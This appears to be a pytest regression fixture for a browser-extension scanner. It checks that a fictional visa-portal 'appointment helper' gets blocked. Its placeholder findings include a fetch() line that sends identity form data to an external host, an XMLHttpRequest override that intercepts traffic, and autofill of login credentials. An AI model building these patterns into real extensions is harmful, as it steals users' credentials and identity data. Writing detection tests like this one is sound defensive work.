"""
Regression fixture: automating a protected portal must reach BLOCK.

This pins the BLOCK outcome (and the three driving detections) for one pattern: an
extension that fills in the sign-in of a protected government portal, takes a
picture of its pages and sends identity data to another server.

SAFETY / DETERMINISM:
- The signal pack below is made up. Its name, id, version and store numbers belong
  to no real extension. The other server is the first host on the rule's own list.
- No live portal calls, no real credentials, no real user data, no network access.
- SAST "findings" are descriptive placeholders, not copied source.

Asserted detections (name-tolerant so this survives the P3 rulepack rename):
- automation / terms-of-service:  TOS_VIOLATION  (a.k.a. PROTECTED_SERVICE_AUTOMATION)
- purpose mismatch:               PURPOSE_MISMATCH
- sensitive identity exfiltration: SENSITIVE_EXFIL (a.k.a. SENSITIVE_IDENTITY_EXFIL)
"""

import pytest

from extension_shield.governance.protected_services import ECOSYSTEM_DOMAINS
from extension_shield.governance.signal_pack import (
    NetworkSignalPack,
    PermissionsSignalPack,
    SastFindingNormalized,
    SastSignalPack,
    SignalPack,
    WebstoreStatsSignalPack,
)
from tests.scoring.decide_pack import decide_pack
from extension_shield.scoring.gates import HardGates
from extension_shield.scoring.models import Decision

# Name aliases bridging current gate IDs to the audit's target names.
AUTOMATION_GATES = {"TOS_VIOLATION", "PROTECTED_SERVICE_AUTOMATION"}
PURPOSE_GATES = {"PURPOSE_MISMATCH"}
EXFIL_GATES = {"SENSITIVE_EXFIL", "SENSITIVE_IDENTITY_EXFIL"}

EXTENSION_ID = "a" * 32
PROCESSOR = ECOSYSTEM_DOMAINS[0]


def _portal_manifest() -> dict:
    """A made-up manifest that asks for the portal and for script injection."""
    return {
        "name": "Appointment Helper Example",
        "description": "Checks and shares open visa appointment slots.",
        "manifest_version": 3,
        "version": "1.0.0",
        "permissions": ["storage", "activeTab", "scripting"],
        "host_permissions": ["https://*.usvisascheduling.com/*"],
        "content_scripts": [
            {
                "js": ["js/html2canvas.js", "js/content.js"],
                "matches": [
                    "https://*.usvisascheduling.com/*/*",
                    "https://atlasauth.b2clogin.com/*",
                ],
            }
        ],
        "externally_connectable": {"matches": [f"https://*.{PROCESSOR}/*"]},
    }


def _portal_signal_pack() -> SignalPack:
    """A made-up signal pack with one finding for each behavior."""
    # Descriptive (non-source) SAST findings, one for each behavior.
    findings = [
        SastFindingNormalized(
            check_id="credential.theft.password_input_hooks",
            file_path="js/content.js",
            line_number=1,
            severity="HIGH",
            message="Writes stored username/password into login form fields on the auth page",
            code_snippet="loginDetails: fills #signInName and #password on b2clogin login",
        ),
        SastFindingNormalized(
            check_id="credential.theft.form_serialization",
            file_path="js/content.js",
            line_number=2,
            severity="HIGH",
            message="Auto-fills security question answers during login",
            code_snippet="securityQuestions auto-fill then click continue",
        ),
        SastFindingNormalized(
            check_id="screenshot-capture",
            file_path="js/content.js",
            line_number=3,
            severity="HIGH",
            message="html2canvas screenshot of appointment page, exported via toDataURL",
            code_snippet="html2canvas(...).then(c => c.toDataURL('image/png'))",
        ),
        SastFindingNormalized(
            check_id="banking.net_sniff.override_fetch_xhr",
            file_path="js/page.js",
            line_number=4,
            severity="HIGH",
            message="Overrides XMLHttpRequest.prototype.open/send to intercept portal API",
            code_snippet="XMLHttpRequest.prototype.send = function(...)",
        ),
        SastFindingNormalized(
            check_id="c2.exfiltration.url_and_userid",
            file_path="js/sw.js",
            line_number=5,
            severity="HIGH",
            message="fetch() sends identity/appointment data to an external third-party endpoint",
            code_snippet=f"fetch('https://app.{PROCESSOR}/push/', {{body: form}})",
        ),
    ]

    pack = SignalPack(
        scan_id="protected-service-example",
        extension_id=EXTENSION_ID,
        sast=SastSignalPack(deduped_findings=findings, files_scanned=8, confidence=0.9),
        permissions=PermissionsSignalPack(
            api_permissions=["storage", "activeTab", "scripting"],
            host_permissions=["https://*.usvisascheduling.com/*"],
            has_broad_host_access=False,
            total_permissions=4,
        ),
        network=NetworkSignalPack(
            enabled=True,
            domains=[f"app.{PROCESSOR}"],
            suspicious_flags={"credential_exfil_pattern": True, "data_harvest_pattern": True},
            confidence=0.8,
        ),
        # No privacy policy is part of why SENSITIVE_EXFIL fires.
        webstore_stats=WebstoreStatsSignalPack(
            installs=1000, rating_avg=4.0, has_privacy_policy=False
        ),
    )
    return pack


@pytest.fixture(scope="module")
def gate_results():
    pack = _portal_signal_pack()
    return HardGates().evaluate_all(pack, _portal_manifest())


def _triggered(gate_results, ids: set) -> bool:
    return any(g.triggered and g.gate_id in ids for g in gate_results)


class TestProtectedServiceBlock:
    def test_overall_verdict_is_block(self):
        pack = _portal_signal_pack()
        result = decide_pack(pack, _portal_manifest())
        assert result.decision == Decision.BLOCK
        # Not flagged as insufficient data - we have real coverage here.
        assert result.insufficient_data is False

    def test_automation_tos_gate_blocks(self, gate_results):
        assert _triggered(gate_results, AUTOMATION_GATES)
        gate = next(g for g in gate_results if g.gate_id in AUTOMATION_GATES and g.triggered)
        assert gate.decision == "BLOCK"

    def test_purpose_mismatch_gate_triggers(self, gate_results):
        assert _triggered(gate_results, PURPOSE_GATES)

    def test_sensitive_identity_exfil_gate_triggers(self, gate_results):
        assert _triggered(gate_results, EXFIL_GATES)

    def test_all_three_required_detections_present(self):
        pack = _portal_signal_pack()
        result = decide_pack(pack, _portal_manifest())
        triggered = set(result.hard_gates_triggered)
        assert triggered & AUTOMATION_GATES, f"missing automation/TOS gate in {triggered}"
        assert triggered & PURPOSE_GATES, f"missing purpose-mismatch gate in {triggered}"
        assert triggered & EXFIL_GATES, f"missing sensitive-exfil gate in {triggered}"
